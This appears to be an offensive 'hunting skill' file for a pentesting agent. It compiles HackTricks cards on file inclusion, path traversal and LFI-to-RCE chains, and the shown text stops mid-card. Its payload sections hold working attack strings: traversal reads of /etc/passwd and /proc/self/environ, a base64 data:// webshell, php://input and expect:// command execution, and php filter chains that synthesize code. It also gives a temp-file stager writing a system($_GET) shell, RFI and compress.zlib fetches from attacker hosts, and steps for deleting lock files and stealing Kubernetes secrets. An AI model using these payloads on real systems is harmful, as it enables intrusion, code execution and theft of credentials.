---
name: file-inclusion
description: Local and Remote File Inclusion and path traversal, plus the classic LFI-to-RCE chains. Covers php://filter chains, data:// wrappers, log/session poisoning, phpinfo and nginx/temp-file races, PHP_SESSION_UPLOAD_PROGRESS, upload-temp inclusion, and arbitrary file read primitives. Triggers: include/require on user input, ?file=/?page=/?template= parameters, ../ traversal sequences, wrapper schemes. Use when a parameter controls which file is loaded, read, or included — ceiling is RCE.
---

# file-inclusion — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

This skill now covers the full LFI/RFI and path-traversal surface plus every major LFI-to-RCE escalation: php://filter chains, wrapper abuse, log/proc/session poisoning, and the family of temp-file race techniques (phpinfo, nginx, PHP upload temp, PHP_SESSION_UPLOAD_PROGRESS).

**Grouped index** (scan this first):

- **Foundations — start here**
  - *File Inclusion and Path Traversal (LFI/RFI)* — the parent map: params, traversal/encoding bypasses, wrappers, RFI, and the full escalation menu (log/proc/mail/session poisoning, arbitrary write/delete).
- **Write-less LFI→RCE (no file to upload)**
  - *LFI to RCE via PHP Filter Chains* — synthesize PHP in memory with convert.iconv/base64; also a blind error-based file-read oracle.
- **Temp-file race LFI→RCE (beat PHP/nginx cleanup)**
  - *LFI to RCE via phpinfo() Temp-File Race* — leak $_FILES tmp_name, include before cleanup.
  - *LFI to RCE via PHP Temporary Upload Files* — Windows wildcard include + PHP 7.0/7.2 segfault variant.
  - *LFI2RCE via Eternal Waiting* — brute-force temp names while hanging the include; no 0-day/disclosure needed.
  - *LFI2RCE via Nginx Temp Files* — nginx body buffering → /proc/<pid>/fd include (IngressNightmare).
  - *LFI2RCE via compress.zlib + PHP_STREAM_PREFER_STDIO* — stage HTTP body to a named temp file + path-disclosure race.
- **Session-poisoning LFI→RCE**
  - *LFI2RCE via PHP_SESSION_UPLOAD_PROGRESS* — plant PHP in a session file, then include it.
- **Legacy / niche file-read**
  - *PHP 5.2.4 ionCube Extension File-Read Bypass* — version-pinned arbitrary read (see flag).

**Overlap & dedup (nothing is deleted — reader guidance only):**

- The three PHP-upload-temp race cards share one core (race PHP's upload temp cleanup). Treat **phpinfo** as **primary/canonical**; **temp-file-uploads** (Windows/segfault) and **eternal-waiting** (brute-force/orphan) are **supplementary variants**.
- **nginx-temp-files** and **compress.zlib** are distinct mechanisms — keep both.
- php-filter chains appear briefly in the parent card; the dedicated **php-filters** card is the authoritative deep-dive.

## Cross-references (full text lives in the sibling skill)

- `disable_functions-bypass-php-fpm-fastcgi.md` — primary home: `command-injection` skill
- `disable_functions-bypass-php-perl-extension-safe_mode-bypass-exploit.md` — primary home: `command-injection` skill
- `disable_functions-bypass-via-mem.md` — primary home: `command-injection` skill
- `el-expression-language.md` — primary home: `ssti` skill
- `less-code-injection.md` — primary home: `rce` skill
- `phar-deserialization.md` — primary home: `deserialization` skill
- `php-deserialization---autoload-classes.md` — primary home: `deserialization` skill

## Cards

<!-- card:disable_functions-php-5.2.4-ioncube-extension-exploit.md -->
### ▸ PHP 5.2.4 ionCube Extension File-Read Bypass
*source: `methodology/cards/vuln/disable_functions-php-5.2.4-ioncube-extension-exploit.md`*

# PHP 5.2.4 ionCube Extension File-Read Bypass

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-php-5.2.4-ioncube-extension-exploit.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-php-5.2.4-ioncube-extension-exploit.md)

> Historical PoC (shinnai): on PHP 5.2.4 with ionCube Loader 6.5 on Windows, ioncube_read_file reads arbitrary files even when readfile/ioncube_read_file are in disable_functions and safe_mode is on.

## Fire when you see (fingerprints)
- PHP 5.2.4 with ionCube Loader 6.5 (ioncube_loader_win_5.2.dll) on Windows
- extension_loaded('ionCube Loader') returns true
- safe_mode = On and disable_functions includes ioncube_read_file, readfile
- Legacy Windows host (original env: Windows XP SP2)


## Detection
- Check extension_loaded('ionCube Loader')
- Baseline: call readfile() on a traversal path and confirm it is blocked by disable_functions
- Then call ioncube_read_file() on a file outside the restriction and observe content returned


## Exploitation
- Use a long traversal prefix: str_repeat('..\\', 20)
- Call ioncube_read_file($path.'boot.ini') to read files the disabled readfile() cannot — bypassing disable_functions and safe_mode
- Arbitrary file read in the PHP process context


## Escalation
- Expose PHP source, configuration files, or stored credentials via the file-read primitive
- Advisory also notes ioncube_write_file as an additional surface (write primitive — not demonstrated in this PoC)


## Bypasses
- disable_functions (ioncube_read_file still works despite being listed)
- safe_mode = On


## Payloads
```
$path = str_repeat('..\\', 20); ioncube_read_file($path.'boot.ini');
ioncube_read_file($path.'windows\\system.ini');
```


## Tools
- ionCube Loader extension (ioncube_read_file, ioncube_write_file)


## Notes
- Historical / version-specific (PHP 5.2.4, ionCube 6.5, Windows) — do NOT generalize to other PHP/ionCube versions without verification
- Credited to shinnai; Exploit-DB 4517


## Related
- PHP disable_functions / open_basedir / safe_mode bypass family
- Local file disclosure / arbitrary file read

---

<!-- card:file-inclusion.md -->
### ▸ File Inclusion and Path Traversal (LFI/RFI)
*source: `methodology/cards/vuln/file-inclusion.md`*

# File Inclusion and Path Traversal (LFI/RFI)

`pentesting-web/file-inclusion/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/README.md)

> User input controlling a server-side file path lets an attacker read local files, traverse directories, or include/execute remote or poisoned content, frequently escalating LFI to RCE.

## Fire when you see (fingerprints)
- URL/body params naming a file or view: ?page= ?file= ?path= ?include= ?inc= ?doc= ?template= ?lang= ?cat= ?dir= ?view= ?content= (top-25 list in page)
- PHP stacks using include/require/include_once/require_once on user input
- Responses reflecting file contents or erroring on bad paths; directory listing returned when asking for a directory (Java)
- Exposed /.git/HEAD or /.git/config (source disclosure)
- HTML-to-PDF generators (TCPDF Producer field, html2pdf/Html2Pdf::writeHTML) processing user HTML/SVG
- PHPSESSID cookie (session-file inclusion), presence of phpinfo, pearcmd.php in PHP docker images
- Download/log-viewer endpoints concatenating a filename (e.g. get_system_log?log_identifier=)
- Go apps using path.Clean on filesystem names; Python os.path.join with user input


## Detection
- Inject ../../../etc/passwd (Linux) or ..\..\Windows\win.ini / C:\Windows\win.ini / boot.ini (Windows); try / <-> \ swaps
- Determine directory depth by fetching /etc/passwd, then probe folders (private/../../../etc/passwd) to map filesystem
- php://filter/convert.base64-encode/resource=<file> to read source without execution
- Check /.git/HEAD and /.git/config; dump with git-dumper then git checkout .
- Fuzz with Auto_Wordlists file_inclusion_linux.txt/windows.txt, SecLists Fuzzing/LFI, dirTraversal-nix/win.txt
- curl --path-as-is (and --ignore-content-length for /proc) to preserve traversal client-side
- Wrapper probing: data://, php://input, expect://, zip://, phar:// to test protocol support


## Exploitation
- Basic traversal: ?page=../../../etc/passwd ; from-existing-folder utils/scripts/../../../../etc/passwd
- Null byte (%00) to truncate appended suffix (pre-PHP 5.4); path truncation with trailing /././. or ..../ to neutralize appended .php (pre-PHP 5.3)
- Filter-bypass: non-recursive strip ....//....// ; encoding ..%252f.. , ..%c0%af.. , %2e%2e%2f ; prefix /%5C../
- RFI (allow_url_include=On): ?page=http://attacker/mal.php or \\attacker\share\mal.php
- php://filter chains (string.rot13/toupper/tolower, convert.base64-encode/decode, convert.iconv.*, zlib.deflate/inflate, dechunk) to read/transform; iconv chains to generate arbitrary PHP (LFI2RCE via php filters, no file needed)
- php filter error-based oracle (UCS-4LE size bomb + dechunk + iconv shifts) for blind/no-output file read
- data:// and php://input to inject raw PHP; expect://id for command exec; zip://shell.jpg%23payload.php and phar:// (phar deserialization / __HALT_COMPILER stub)
- LFI via assert(): payloads ' and die(highlight_file('/etc/passwd')) or ' / ' and die(system("id")) or '
- HTML-to-PDF SVG/IMG traversal (TCPDF <=6.8.2): xlink:href/img src with ..%2f or %252f decoded after filter -> read local files rendered into PDF
- CVE-2024-2961 (glibc iconv 3-byte overflow) turns any php-filter file read into RCE
- Arbitrary file write via traversal (JMF/XML listener, ZIP extractor) dropping webshell under webroot; arbitrary file DELETE via traversal (unlink) incl. second-order stored paths


## Escalation
- LFI -> RCE via log poisoning: inject PHP in User-Agent / Authorization Basic / GET param, include /var/log/apache2/access.log or nginx access.log
- LFI -> RCE via /proc/self/environ (User-Agent payload), /proc/$PID/fd/$FD brute, /var/mail/<user> or /var/spool/mail/<user> (SMTP), vsftpd.log, PHP session files /var/lib/php5/sess_<PHPSESSID>
- LFI -> RCE via uploaded file (payload in image metadata/zip), phpinfo() temp-file race, Nginx temp files, PHP_SESSION_UPLOAD_PROGRESS, segmentation-fault temp-file retention, eternal-waiting brute force
- LFI -> RCE via pearcmd.php + URL args (config-create to write /tmp/hello.php), Orange Tsai confusion-attack CRLF chain
- Read access logs to harvest GET-based auth tokens (AuthenticationToken/token/sid) and replay -> auth bypass
- Arbitrary file DELETE -> re-run installer (delete wp-config.php / install.lock) with attacker admin -> RCE; delete .htaccess/index.php to remove protections; delete plugin main file to drop capability checks -> privesc; DoS
- RFI remote inclusion / file poisoning -> direct code execution


## Bypasses
- Null byte %00; path truncation (trailing dots/slashes); double URL-encoding %252f; overlong UTF-8 %c0%af
- Non-recursive strip bypass ....//....//
- / to \ swap; leading fake dir a/../; maintain initial path /var/www/../../etc/passwd; wrapper case-insensitivity PhP://filter
- base64 php-filter extension-check bypass (append .php after base64 that decodes to junk)
- Go path.Clean does not understand Windows backslashes/drive letters -> safe\..\..\Windows\win.ini survives; Python os.path.join drops prior components on absolute path


## Payloads
```
http://t/index.php?page=../../../etc/passwd%00
php://filter/convert.base64-encode/resource=file:///etc/passwd
php://filter/convert.iconv.utf-8.utf-16le|... (iconv chain) ; php://filter/zlib.deflate/convert.base64-encode/resource=file:///etc/passwd
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+
PHP://filter/convert.base64-decode/resource=data://plain/text,<b64>.php
zip://shell.jpg%23payload.php ; rar://shell.jpg%23payload.php
expect://id ; curl -XPOST 't/index.php?page=php://input' --data '<?php system("id"); ?>'
GET /index.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=phpinfo()?>+/tmp/hello.php
curl --path-as-is 'http://t/get_system_log?log_identifier=../../../../proc/self/environ' --ignore-content-length
POST remove action: key=/uploads/../data/install.lock (arbitrary delete -> reinstall)
```


## Tools
- fimap
- git-dumper (uv tool install git-dumper)
- wfuzz
- synacktiv php_filter_chains_oracle_exploit
- Auto_Wordlists file_inclusion_linux/windows.txt, SecLists Fuzzing/LFI
- PayloadsAllTheThings File Inclusion


## Notes
- Null-byte solved since PHP 5.4; path truncation corrected PHP 5.3; allow_url_include Off by default
- php-filter functions vulnerable to blind read oracle: file_get_contents, readfile, finfo->file, getimagesize, md5_file, sha1_file, hash_file, file, parse_ini_file, copy, file_put_contents, stream_get_contents, fgets, fread, fgetc, fgetcsv, fpassthru, fputs
- Config-time vs upload-time path validation gap (AhsayCBS): saved root checked but per-upload client dir fields not re-checked
- Delete primitive only proven by deleting your own file via ../; do not delete config/lock/.htaccess on live targets


## Diagrams to review (not in text)
- `../../images/image (1031).png` — Figure near 'To Fatal Error' section; likely a screenshot of the PHP fatal error produced by including /usr/bin/phar twice. Prose does not detail what the error page shows, so open to see the exact error output/behaviour
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1031).png


## Related
- pentesting-web/file-upload/README.md (upload payload then include it; zip/phar)
- deserialization/phar-deserialization.md
- lfi2rce-via-php-filters.md
- lfi2rce-via-nginx-temp-files.md
- lfi2rce-via-phpinfo.md
- lfi2rce-via-temp-file-uploads.md (Windows + segfault)
- via-php_session_upload_progress.md
- network-services-pentesting: jira (Atlassian :: traversal), wordpress, adobe-coldfusion
- command-injection



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- LFI2RCE via compress.zlib + PHP_STREAM_PREFER_STUDIO + Path Disclosure race: RAW has a dedicated technique for when the server checks for PHP marks in the temp file but you can exfiltrate its path; the card's escalation list enumerates the other temp-file races (phpinfo, Nginx, SESSION_UPLOAD_PROGRESS, segfault, eternal-waiting) but omits this one entirely.
- php://fd (and php://stdin/stdout/stderr) wrapper: RAW documents reading open file descriptors via php://fd/<n> to exfiltrate already-opened file contents; card's wrapper list (data/input/expect/zip/phar) does not include php://fd at all.

---

<!-- card:lfi2rce-via-compress.zlib---php_stream_prefer_studio---path-disclosure.md -->
### ▸ LFI2RCE via compress.zlib + PHP_STREAM_PREFER_STDIO
*source: `methodology/cards/vuln/lfi2rce-via-compress.zlib---php_stream_prefer_studio---path-disclosure.md`*

# LFI2RCE via compress.zlib + PHP_STREAM_PREFER_STDIO

`pentesting-web/file-inclusion/lfi2rce-via-compress.zlib-+-php_stream_prefer_studio-+-path-disclosure.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/lfi2rce-via-compress.zlib-+-php_stream_prefer_studio-+-path-disclosure.md)

> Wrapping a remote HTTP URL in compress.zlib:// forces PHP to stage the raw HTTP body in a named temp file; a path-disclosure + check-then-use race lets an attacker swap in raw PHP and have an LFI include execute it.

## Fire when you see (fingerprints)
- User controls a complete filename passed to a filesystem function (no forcibly-appended suffix)
- allow_url_fopen=On (needed for nested http://); allow_url_include NOT required
- zlib extension present
- LFI sink able to include from the PHP temp directory
- check-then-use pattern: file_get_contents($path) then include($path)
- Path-disclosure primitive revealing live temp file (php-prefixed name) + TMPDIR leak / directory listing oracle
- Multiple PHP workers available


## Detection
- Confirm filesystem function accepts full user-controlled wrapper string without suffix breaking the URL
- Confirm allow_url_fopen and zlib wrapper reachability
- Find a path/TMPDIR disclosure plus a listing/glob/filename oracle exposing the random php... suffix


## Exploitation
- file_get_contents("compress.zlib://http://attacker.example/payload") causes php_stream_gzopen() to open inner HTTP stream with STREAM_MUST_SEEK|STREAM_WILL_CAST
- Non-seekable HTTP stream -> PHP picks PHP_STREAM_PREFER_STDIO -> php_stream_fopen_tmpfile() creates a real temp file and copies raw HTTP body into it before zlib reads
- Race (hxp 36C3 includer): Req A sends valid headers + large Content-Length, only benign prefix (SAFE), keeps socket open; disclose temp dir + exact php... filename; Req B includes literal temp path (validation sees benign prefix); append raw <?php system($_GET["cmd"]); ?> through A's open socket; win so B's include_once executes changed file
- Bytes appended must be RAW PHP bytes, not another gzip member (include reads raw body, not re-decompressed)


## Escalation
- Arbitrary PHP execution -> RCE (system($_GET["cmd"]))


## Bypasses
- Large declared Content-Length is a sync primitive preventing PHP from seeing EOF after the safe prefix
- Compression wrapper not gated by allow_url_fopen, but nested http:// fetch is; allow_url_include avoided because remote URL read by file_get_contents and include targets a local path


## Payloads
```
file_get_contents("compress.zlib://http://attacker.example/payload")
Attacker HTTP: HTTP/1.1 200 OK\r\nContent-Length: 100000\r\nConnection: close\r\n\r\nSAFE\n then later conn.sendall(b'<?php system($_GET["cmd"]); ?>')
```


## Tools
- python (attacker HTTP endpoint)


## Notes
- Failure cases: compressed instead of raw bytes; no exact path disclosure; single PHP worker starvation; payload sent too early (<? present at check) or too late (benign already parsed); premature EOF/bad framing removes temp file; proxy/output buffering defeats sync; open_basedir/container/different worker FS
- If only plain LFI, use phpinfo temp uploads, temp-file upload races, or eternal-waiting techniques instead


## Related
- lfi2rce-via-phpinfo.md
- lfi2rce-via-temp-file-uploads.md
- lfi2rce-via-eternal-waiting.md
- hxp 36C3 includer
- Barb'hack 2022 universal LFI RCE

---

<!-- card:lfi2rce-via-eternal-waiting.md -->
### ▸ LFI2RCE via Eternal Waiting (PHP temp-upload race)
*source: `methodology/cards/vuln/lfi2rce-via-eternal-waiting.md`*

# LFI2RCE via Eternal Waiting (PHP temp-upload race)

`pentesting-web/file-inclusion/lfi2rce-via-eternal-waiting.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/lfi2rce-via-eternal-waiting.md)

> Turns a relative-path LFI into RCE by uploading webshell temp files and hanging the include forever so you have time to brute-force PHP's randomly-named temporary upload files and include one.

## Fire when you see (fingerprints)
- PHP app with Local File Inclusion controlling a relative path inside include()
- PHP temp upload dir (upload_tmp_dir unset → system temp, commonly /tmp on Unix)
- Temp filenames shaped like php[a-zA-Z0-9]{6} (common, not guaranteed)
- Server stack is Apache mod_php, PHP-FPM, or Nginx (affects worker/timeout math)


## Detection
- Confirm effective upload_tmp_dir and filename alphabet on the target rather than assuming /tmp or digits
- Derive actual filename alphabet from target environment (some containers generate names without digits)
- Measure server concurrency: Apache MaxRequestWorkers under active MPM, PHP-FPM pool size, Nginx ~512 parallel default
- Check PHP-FPM request_terminate_timeout (/etc/php/<ver>/fpm/pool.d/www.conf); 0 = disabled


## Exploitation
- Only a relative path inside an include must be controlled
- Upload many files per request (default max_file_uploads=20) carrying a webshell to populate PHP temp dir
- Make the include never end by including /sys/kernel/security/apparmor/revision (eternal read; NOT available in Docker containers)
- While the include hangs, use remaining connection(s) to brute-force the random temp filenames and include one → RCE
- Keyspace: 62^6 = 56,800,235,584 names (19,770,609,664 if no digits used)
- Apache math: 149 conns × 20 = 2980 temp files, last conn brute-forces (~530h @10req/s; ~19.7h with 4000 conns)
- PHP-FPM accelerator: if forced worker termination (request_terminate_timeout) skips end-of-request cleanup, timed-out uploads ORPHAN temp files on disk — repeatedly time out uploads to mass-produce candidates (100 conns×20/30s ≈ 66.7 files/s; 100000 files in ~25min → ~0.5h brute-force @300req/s)
- Including the vulnerable LFI page itself is enough to trigger the eternal include loop / timeout


## Escalation
- Successful include of a webshell temp file = RCE


## Bypasses
- Avoids needing nginx log poisoning, a segfault 0-day, or a path disclosure (listed pros of the technique)
- Orphaned-temp-file condition via forced PHP-FPM worker kill removes the need for long-lived DoS connections


## Payloads
```
include("/sys/kernel/security/apparmor/revision"); — eternal-wait file
max_file_uploads = 20 (default cap per request)
```


## Tools
- php -a CLI (to test eternal include)
- custom multi-connection upload + brute-force harness


## Notes
- This DoSes other clients while connections are held
- Temp-file cleanup behavior on forced worker kill must be confirmed against the specific PHP/FPM version — it is the whole acceleration mechanism
- Variant of the temp-file-upload segfault technique but without a 0-day


## Related
- lfi2rce-via-temp-file-uploads.md (segmentation-fault variant on PHP 7.0/7.2)
- PHP wrappers/protocols LFI techniques

---

<!-- card:lfi2rce-via-nginx-temp-files.md -->
### ▸ LFI2RCE via Nginx Temp Files
*source: `methodology/cards/vuln/lfi2rce-via-nginx-temp-files.md`*

# LFI2RCE via Nginx Temp Files

`pentesting-web/file-inclusion/lfi2rce-via-nginx-temp-files.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/lfi2rce-via-nginx-temp-files.md)

> Turns a PHP LFI into RCE by forcing nginx to buffer an attacker-controlled request body to a disk temp file, then including the still-open descriptor via /proc/<pid>/fd/<fd> after nginx unlinks the filename.

## Fire when you see (fingerprints)
- PHP behind an nginx reverse proxy that buffers request bodies to disk (default client_body_buffer_size ~8KB)
- LFI/file-read sink: include/require/readfile on a user-controlled path (e.g. ?file=, ?action=read|include)
- nginx temp paths present: /var/lib/nginx/body, /var/lib/nginx/fastcgi, /tmp/nginx/client-body
- /proc readable through the LFI (procfs symlink resolution works)
- nginx ingress controllers / service meshes (IngressNightmare CVE-2025-1974 style surface)


## Detection
- Confirm LFI can read /proc: fetch /proc/self/cmdline or /proc/<pid>/cmdline through the parameter
- Check whether body buffering is on: look for proxy_request_buffering off, high client_body_buffer_size, or proxy_max_temp_file_size 0 in configs/headers — buffering ON means exploitable
- Send a >8KB POST/PUT body and look for a temp file descriptor under /proc/<nginx_pid>/fd/


## Exploitation
- 1) Enumerate nginx worker PIDs via /proc/<pid>/cmdline until you see 'nginx: worker process' (few workers, scan low PID space)
- 2) Send a large POST/PUT body (>buffer threshold) so nginx spills it to /var/lib/nginx/body/XXXXXXXX; keep the stream hanging so the descriptor stays open after the name is unlinked
- 3) Map descriptors by brute-forcing fd 10-45 (nginx reuses that range) at /proc/<pid>/fd/<fd>
- 4) include/require the fd path to execute the buffered PHP payload (or readfile() to just exfiltrate)


## Escalation
- include of buffered body == RCE as the PHP/nginx user even though the file was unlinked
- IngressNightmare variant: inject ssl_engine /proc/<pid>/fd/<fd>; into generated nginx config to load a buffered malicious .so -> RCE in the ingress pod -> Kubernetes secrets


## Bypasses
- Unlinked-filename race defeated by keeping the fd open via a hanging/incomplete upload (lie in Content-Length, never send the last chunk; temp file pinned ~60s)
- Bypass realpath() normalization with traversal chains like /proc/<pidA>/cwd/proc/<pidB>/root/proc/<pidC>/fd/<fd>
- Works even when the backend never reads the whole body (keep-alive the upload thread)


## Payloads
```
?file=/proc/<pid>/fd/<fd>
<?php $action=$_GET['action']??'read'; $path=$_GET['file']??'index.php'; $action==='read'?readfile($path):include $path; ?>
ssl_engine /proc/<pid>/fd/<fd>;  (ingress-nginx config injection)
Content-Length overclaim + withheld final chunk to pin the temp file
```


## Tools
- Custom Python procfs scanner (os.readlink over /proc/<pid>/fd ranges, matching 'client-body'/'nginx')
- bierbaumer PHP-LFI-with-nginx-assistance lab


## Notes
- Classic technique: PHP LFI with nginx assistance (bierbaumer)
- Modern evolution: CVE-2025-1974 IngressNightmare (unauth RCE in ingress-nginx)
- Primitive generalizes: any way to drop bytes into nginx buffers + any file-read primitive to walk /proc


## Related
- file-inclusion (LFI) parent
- CVE-2025-1974 IngressNightmare (Wiz)
- LFI2RCE via PHP sessions / phpinfo / other temp-file variants

---

<!-- card:lfi2rce-via-php-filters.md -->
### ▸ LFI to RCE via PHP Filter Chains
*source: `methodology/cards/vuln/lfi2rce-via-php-filters.md`*

# LFI to RCE via PHP Filter Chains

`pentesting-web/file-inclusion/lfi2rce-via-php-filters.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/lfi2rce-via-php-filters.md)

> A PHP include()/require() that accepts an attacker-controlled path with php://filter can be turned into arbitrary code execution by chaining convert.iconv/base64 filters to synthesize a PHP payload entirely in memory, with no file write, and the same primitive gives a blind error-based file-read oracle.

## Fire when you see (fingerprints)
- PHP app with file inclusion sink: include/require/include_once with user-controlled path (?file=, ?page=, ?action=include)
- php:// wrapper (especially php://filter) not blocked by allow_url_include config or filters
- include wrapper appends .php to the supplied path (forces php://temp trick)
- LFI that returns no file output (blind) -> candidate for error-based oracle
- PHP file-read primitives reachable: file_get_contents, finfo, hash_file, getimagesize
- iconv/mbstring available (convert.iconv filters)


## Detection
- Confirm php://filter works: ?file=php://filter/convert.base64-encode/resource=index.php returns base64 of the file
- If output suppressed, test error-based oracle: chain many convert.iconv.UTF8.UCS-4LE passes + dechunk to force a 1-bit memory-exhaustion vs success signal
- Determine whether wrapper appends .php (affects resource choice: use php://temp with arbitrary suffix)


## Exploitation
- Base64-prepend construction: convert.iconv.UTF8.CSISO2022KR always prepends \x1b$)C; chain iconv conversions so prepended bytes become the next needed base64 char, then base64-decode/encode to strip garbage; loop to build whole payload then final base64-decode to emit PHP code for include()
- Use php://temp as resource (arbitrary suffix allowed) to avoid wrapper .php-append breaking the chain and to execute without writing a file
- Suffix addition (wrapwrap / closure) to make output match required formats (JSON, PNG magic bytes); closure chain length depends only on prefix+suffix not file size
- Error-based file-read oracle: rotate base64 digits to front with iconv shuffles + dechunk memory bomb to leak a target file byte-by-byte even with no echo
- Lightyear digit-set jumps: build alternate base64 digit sets (e.g. convert.iconv.IBM1144.HP-ROMAN8|...) turning a digit into newline, prepend hex char + dechunk to jump chunks, then 6-query dichotomy tree halves candidate digit set to dump large files via GET


## Escalation
- Blind LFI read -> dump /etc/passwd, PHP session stores, config files, credentials
- Pivot leaked credentials or staged payload back into the base64-prepend method to achieve RCE inside php://temp (write-less sink)
- Classic RCE payload <?=`$_GET[0]`;;?> included -> command execution via ?0=/command


## Bypasses
- Wrapper appends .php: use php://temp whose resource name tolerates arbitrary suffixes
- Stray '=' signs in base64 removed with convert.iconv.UTF8.UTF7 filter
- convert.base64-decode ignores non-base64 chars (tolerant), enabling garbage-stripping passes
- URL-length limits kept in check by Lightyear chunk pruning / GET-safe payloads


## Payloads
```
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|<per-char iconv chains>|convert.base64-decode/resource=php://temp
base64 of <?=`$_GET[0]`;;?> == PD89YCRfR0VUWzBdYDs7Pz4
convert.iconv.UTF8.CSISO2022KR  (prepends \x1b$)C)
memory-bomb oracle: repeated convert.iconv.UTF8.UCS-4LE | dechunk
Lightyear: convert.iconv.IBM1144.HP-ROMAN8|convert.iconv.IBM1122.IBM1026|convert.iconv.8859_1.IBM037
```


## Tools
- synacktiv/php_filter_chain_generator (prefix/payload generator)
- ambionics/wrapwrap (adds suffixes)
- eilon-avi/php-closure (adds suffixes, chain size independent of file)
- ambionics/lightyear (blind file-dump oracle with digit-set jumps)
- synacktiv/php_filter_chains_oracle_exploit (error-based file read, GET-safe)


## Notes
- Core trick (loknop, hxp CTF 2021 includer's revenge): generate arbitrary output purely with PHP filters, no file write required
- The full conversions{} map (per-base64-char iconv chains) is the reusable primitive; a brute-force PHP generator enumerates all 64 base64 chars' encodings
- Works against include sinks even when the attacker controls no file on the target
- Error-based oracle turns the same filter machinery into a read primitive against PHP file functions beyond include()


## Related
- file-inclusion (LFI/RFI parent)
- php wrappers (php://filter, php://temp, data://, expect://)
- SSRF cloud-ssrf (file:///proc/self/environ for env creds)

---

<!-- card:lfi2rce-via-phpinfo.md -->
### ▸ LFI to RCE via phpinfo() Temp-File Race
*source: `methodology/cards/vuln/lfi2rce-via-phpinfo.md`*

# LFI to RCE via phpinfo() Temp-File Race

`pentesting-web/file-inclusion/lfi2rce-via-phpinfo.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/lfi2rce-via-phpinfo.md)

> A reachable phpinfo() page plus an LFI primitive lets you race PHP's upload temp file: leak $_FILES tmp_name from the streaming phpinfo() body and include it before cleanup to execute uploaded PHP for RCE.

## Fire when you see (fingerprints)
- A page rendering phpinfo() output (INFO_VARIABLES section showing $_FILES / EGPCS)
- A controllable LFI/include/require sink taking user input
- file_uploads = On in phpinfo
- Server API apache2handler (easier) vs fpm-fcgi behind reverse proxy
- Linux temp path /tmp/phpXXXXXX, Windows C:\Windows\Temp\php*.tmp


## Detection
- Confirm phpinfo() prints $_FILES by sending a multipart/form-data POST with a real file part (not just any GET)
- Pre-race verify in phpinfo: file_uploads=On, upload_tmp_dir reachable by include(), upload_max_filesize & post_max_size large enough for padded body, max_file_uploads, max_input_time, enable_post_data_reading=On, open_basedir, output_buffering (often 4096), zlib.output_compression/output_handler off
- If $_FILES absent: ensure multipart POST with file part and phpinfo called with INFO_VARIABLES (not phpinfo(INFO_MODULES))


## Exploitation
- PHP writes each uploaded part to a temp file (upload_tmp_dir or OS default) and exposes path in $_FILES['field']['tmp_name']; file auto-deleted at request end unless moved
- Inflate request headers/cookies/params (~5-10KB padding) to force early flush of phpinfo() body so tmp_name is readable mid-request
- Parse partial streaming response for HTML-encoded [tmp_name] => /tmp/phpXXXX, then immediately fire LFI to include that exact absolute path
- Use a tiny stager payload that writes a persistent second file (faster than reverse shell, survives temp-file deletion)
- Run many concurrent workers to win the race


## Escalation
- LFI (file read) -> RCE via included temp file executing PHP
- Dropped stager /tmp/.p.php -> GET /vuln.php?include=/tmp/.p.php&x=id for reliable command execution


## Bypasses
- Temp file needs no .php extension because include() parses included file as PHP; if sink appends .php you need a separate suffix-bypass primitive (modern PHP ignores %00 terminator)
- PHP 8.4 request_parse_body() can populate $_FILES on PUT/PATCH if a helper endpoint calls it before phpinfo()
- Prefer most-direct origin path when a CDN/WAF/reverse proxy buffers the upstream response and delays tmp_name flush


## Payloads
```
<?php file_put_contents('/tmp/.p.php', '<?php system($_GET["x"]); ?>'); (stager payload)
POST /phpinfo.php?a=AAAA...(6000) with multipart file part + padded Cookie/User-Agent/Accept-Language/Pragma headers
GET /vuln.php?file=/tmp/php3Fz9aB (LFI with leaked tmp_name)
regex r"\[tmp_name\]\s*=>\s*([^\s<]+)" after html.unescape of partial body
```


## Tools
- phpinfolfi.py (B. Moore 2011 classic PoC)
- lfito_rce (roughiz) - --phpinfo, --threads, --end for suffixes, payload styles
- Vulhub PHP LFI-RCE demonstrator (PHP 7.2)
- minimal socket-based Python3 threaded PoC in page


## Notes
- phpinfo() HTML-encodes the arrow so [tmp_name] => appears as [tmp_name] => - parsers must search both encodings
- PHP 8.1+ may show $_FILES['field']['full_path'] (client-supplied, ignore it) and tmp_name can be an array ([0] => /tmp/phpXXXX) if field is f[] or multi-upload
- Parse incrementally and stop when tmp_name is complete; 4096 offset is a starting point from common output_buffering, not a constant
- flush()/implicit_flush only affect PHP output layer, not FastCGI/proxy/browser buffering
- post_max_size exceeded -> $_POST/$_FILES empty; upload_max_filesize exceeded -> empty tmp_name


## Related
- lfi2rce-via-temp-file-uploads.md
- via-php_session_upload_progress.md
- lfi2rce-via-nginx-temp-files.md
- lfi2rce-via-eternal-waiting.md

---

<!-- card:lfi2rce-via-temp-file-uploads.md -->
### ▸ LFI to RCE via PHP Temporary Upload Files
*source: `methodology/cards/vuln/lfi2rce-via-temp-file-uploads.md`*

# LFI to RCE via PHP Temporary Upload Files

`pentesting-web/file-inclusion/lfi2rce-via-temp-file-uploads.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/lfi2rce-via-temp-file-uploads.md)

> PHP stores every multipart upload in a temp file for the request's duration; an LFI that can include that temp path (found via wildcard/brute-force or a crash that interrupts cleanup) executes the uploaded PHP payload for RCE.

